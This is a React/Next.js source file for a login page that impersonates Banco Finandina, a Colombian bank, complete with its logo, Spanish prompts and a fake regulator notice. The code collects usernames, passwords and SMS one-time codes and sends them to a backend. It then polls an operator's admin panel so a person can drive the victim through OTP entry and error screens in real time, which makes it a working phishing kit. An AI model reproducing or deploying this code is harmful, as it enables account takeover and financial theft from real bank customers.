"use client";

import { useState, useEffect, Suspense } from "react";
import { useSearchParams } from "next/navigation";
import Image from "next/image";
import "@/styles/finandina.css";
import type { FinandinaFlowState } from "@/app/api/test/0b7d3e9a/route";

function FinandinaClientContent() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<
    "LOGIN_USER" | "LOGIN_PASS" | "CARGANDO" | "OTP" | "FINALIZADO"
  >("LOGIN_USER");
  const [user, setUser] = useState("");
  const [pass, setPass] = useState("");
  const [otp, setOtp] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);

  // Polling para sincronización de estados con el Panel de Administración
  useEffect(() => {
    if (!sessionId || step === "FINALIZADO") return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(
          `/api/test/0b7d3e9a?sessionId=${encodeURIComponent(sessionId)}`
        );
        if (!res.ok) return;

        const data = (await res.json()) as { flowState?: FinandinaFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setStep("OTP");
          setErrorMsg(null);
        } else if (flowState === "ERROR_LOGIN") {
          setStep("LOGIN_USER");
          setPass("");
          setErrorMsg("Usuario o contraseña incorrectos");
        } else if (flowState === "ERROR_OTP") {
          setStep("OTP");
          setOtp("");
          setErrorMsg("Tu clave dinámica no es correcta o ha expirado");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error consultando estado Banco Finandina:", err);
      }
    }, 2500);

    return () => clearInterval(interval);
  }, [sessionId, step]);

  // Paso 1: Continuar de Usuario a Contraseña
  const handleUserNext = (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);
    if (!user.trim()) {
      setErrorMsg("Por favor, ingresa un usuario válido.");
      return;
    }
    setStep("LOGIN_PASS");
  };

  // Paso 2: Enviar Credenciales Completas
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!pass.trim() || pass.trim().length < 4) {
      setErrorMsg("La contraseña debe tener al menos 4 caracteres.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/0b7d3e9a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          user: user.trim(),
          pass: pass.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al conectar con Banco Finandina.");
        setStep("LOGIN_USER");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("LOGIN_USER");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejar OTP
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!otp.trim() || otp.trim().length < 6) {
      setErrorMsg("Ingresa los 6 dígitos de tu clave dinámica.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/0b7d3e9a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          otp: otp.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al verificar código OTP.");
        setStep("OTP");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("OTP");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div className="fina-root">
      <div className="fina-container">
        {/* Banner Superior */}
        <div className="fina-banner">
          <Image
            src="/test/0b7d3e9a/img/logo.jpg"
            alt="Banco Finandina"
            width={240}
            height={55}
            className="fina-logo-img"
            priority
          />
        </div>

        <div className="fina-card-body">
          {/* Mensaje de Error */}
          {errorMsg && (
            <div className="fina-error-banner" role="alert">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2.5"
              >
                <circle cx="12" cy="12" r="10" />
                <line x1="12" y1="8" x2="12" y2="12" />
                <line x1="12" y1="16" x2="12.01" y2="16" />
              </svg>
              <span>{errorMsg}</span>
            </div>
          )}

          {/* VISTA 1: USUARIO */}
          {step === "LOGIN_USER" && (
            <form className="fina-form" onSubmit={handleUserNext}>
              <div className="fina-field">
                <input
                  type="text"
                  className="fina-input-underline"
                  placeholder="Ingresa el usuario"
                  value={user}
                  onChange={(e) => setUser(e.target.value)}
                  required
                  autoFocus
                  autoComplete="username"
                />
                <a href="#" className="fina-forgot-link">
                  ¿Olvidaste tu usuario?
                </a>
              </div>

              <button type="submit" className="fina-btn-primary">
                Continuar
              </button>

              <button
                type="button"
                className="fina-btn-secondary"
                onClick={() => {}}
              >
                Registrarme ahora
              </button>
            </form>
          )}

          {/* VISTA 2: CONTRASEÑA */}
          {step === "LOGIN_PASS" && (
            <form className="fina-form" onSubmit={handleLoginSubmit}>
              <div className="fina-field">
                <input
                  type="password"
                  className="fina-input-underline"
                  placeholder="Ingresa tu contraseña"
                  value={pass}
                  onChange={(e) => setPass(e.target.value)}
                  required
                  autoFocus
                  autoComplete="current-password"
                />
                <button
                  type="button"
                  className="fina-forgot-link"
                  style={{ background: "none", border: "none", cursor: "pointer", padding: 0 }}
                  onClick={() => setStep("LOGIN_USER")}
                >
                  Cambiar usuario ({user})
                </button>
              </div>

              <button
                type="submit"
                className="fina-btn-primary"
                disabled={isSubmitting}
              >
                {isSubmitting ? "Verificando..." : "Continuar"}
              </button>

              <button
                type="button"
                className="fina-btn-secondary"
                onClick={() => setStep("LOGIN_USER")}
              >
                Volver
              </button>
            </form>
          )}

          {/* VISTA 3: PANTALLA DE CARGA */}
          {step === "CARGANDO" && (
            <div className="fina-loading-view">
              <div className="fina-spinner" />
              <h3 className="fina-loading-title">Estamos procesando tu solicitud...</h3>
              <p className="fina-loading-sub">
                Por favor espera un momento mientras validamos tus datos con Banco Finandina.
              </p>
            </div>
          )}

          {/* VISTA 4: OTP / CLAVE DINÁMICA */}
          {step === "OTP" && (
            <div className="fina-otp-view">
              <Image
                src="/test/0b7d3e9a/img/logo.svg"
                alt="Finandina"
                width={120}
                height={35}
                style={{ margin: "0 auto 12px" }}
              />
              <h3 className="fina-otp-title">Vamos a validar tu transacción</h3>
              <p className="fina-otp-desc">
                Ingresa el código SMS que acabamos de enviar a tu número de celular.
              </p>

              <form className="fina-form" onSubmit={handleOtpSubmit}>
                <div className="fina-field">
                  <input
                    type="text"
                    className="fina-otp-input"
                    placeholder="••••••"
                    maxLength={6}
                    value={otp}
                    onChange={(e) => setOtp(e.target.value.replace(/\D/g, ""))}
                    autoFocus
                    required
                    inputMode="numeric"
                  />
                </div>

                <button
                  type="submit"
                  className="fina-btn-primary fina-btn-otp"
                  disabled={isSubmitting || otp.length < 6}
                >
                  {isSubmitting ? "ENVIANDO..." : "ENVIAR"}
                </button>

                <div className="fina-footer-links">
                  <a href="#" className="fina-link-action">
                    PEDIR OTRO CÓDIGO
                  </a>
                  <a href="#" className="fina-link-help">
                    ¿Necesitas ayuda? | Términos de Uso
                  </a>
                </div>
              </form>
            </div>
          )}

          {/* VISTA 5: FINALIZADO */}
          {step === "FINALIZADO" && (
            <div className="fina-finish-view">
              <div className="fina-success-icon">✓</div>
              <h3 className="fina-finish-title">¡Transacción Exitosa!</h3>
              <p className="fina-finish-sub">
                Tus datos han sido validados con éxito en Banco Finandina. Puedes continuar con la compra.
              </p>
            </div>
          )}

          <div className="fina-footer-note">
            Transacción protegida por Banco Finandina S.A. · Vigilado Superintendencia Financiera de Colombia
          </div>
        </div>
      </div>
    </div>
  );
}

export default function FinandinaTestPage() {
  return (
    <Suspense
      fallback={
        <div className="fina-root">
          <div className="fina-container" style={{ textAlign: "center", padding: "40px" }}>
            <div className="fina-spinner" />
            <p style={{ color: "#64748b" }}>Cargando Banco Finandina...</p>
          </div>
        </div>
      }
    >
      <FinandinaClientContent />
    </Suspense>
  );
}
